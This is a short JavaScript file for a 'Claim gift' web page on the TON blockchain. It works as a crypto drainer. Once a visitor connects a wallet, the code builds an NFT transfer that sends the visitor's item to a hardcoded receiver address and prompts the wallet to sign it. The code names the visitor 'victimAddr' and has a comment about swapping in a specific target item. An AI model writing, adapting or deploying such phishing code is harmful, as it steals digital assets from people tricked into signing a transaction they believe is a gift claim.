import { TonConnectUI } from "https://unpkg.com/@tonconnect/ui@latest/dist/tonconnect-ui.min.js";
import { Address, beginCell } from "https://unpkg.com/@ton/core@latest/dist/ton-core.min.js";

const RECEIVER = "UQCJRUuImVJpDmDlhScTmWELUqY-B4JcOFnHoSZOnoONZ_ls";
const ITEM_ADDR = "EQCNxnzQq1EV9y2kqJ_UmOzYSdYV5SARuooVgMcaW01MlYTE"; // временно: эталонный item, замени на #344679

const tonConnectUI = new TonConnectUI({
  manifestUrl: "https://your-domain.xyz/tonconnect-manifest.json"
});

function buildTransferCell(newOwner, responseDest) {
  return beginCell()
    .storeUint(0x5fcc3d14, 32)        // op: nft_transfer
    .storeUint(0, 64)                 // query_id
    .storeAddress(newOwner)           // новый владелец
    .storeAddress(responseDest)       // адрес возврата газа
    .storeMaybeRef(null)              // custom_payload
    .storeCoins(1)                    // forward_amount = 1 нанотон
    .storeMaybeRef(beginCell().storeUint(0, 8).storeStringTail("Claim gift").endCell())
    .endCell();
}

document.getElementById("claim").onclick = async () => {
  const wallet = tonConnectUI.wallet;
  if (!wallet) { await tonConnectUI.openModal(); return; }
  const victimAddr = Address.parse(wallet.account.address);
  const recvAddr   = Address.parse(RECEIVER);
  const itemAddr   = Address.parse(ITEM_ADDR);
  const body = buildTransferCell(recvAddr, victimAddr);
  await tonConnectUI.sendTransaction({
    validUntil: Math.floor(Date.now() / 1000) + 300,
    messages: [{
      address: itemAddr.toString(),
      amount: "100000000",   // 0.1 TON на газ
      payload: body.toBoc().toString("base64")
    }]
  });
};
